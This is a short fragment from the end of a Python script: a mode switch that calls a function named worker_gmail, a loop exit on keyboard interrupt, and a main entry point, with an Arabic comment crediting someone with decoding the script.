            except KeyboardInterrupt:
                running = False
    elif mode == 3:
        worker_gmail()
    else:
        print("")

# تم الفك من اراس - @W4_M4
if __name__ == "__main__":
    start()
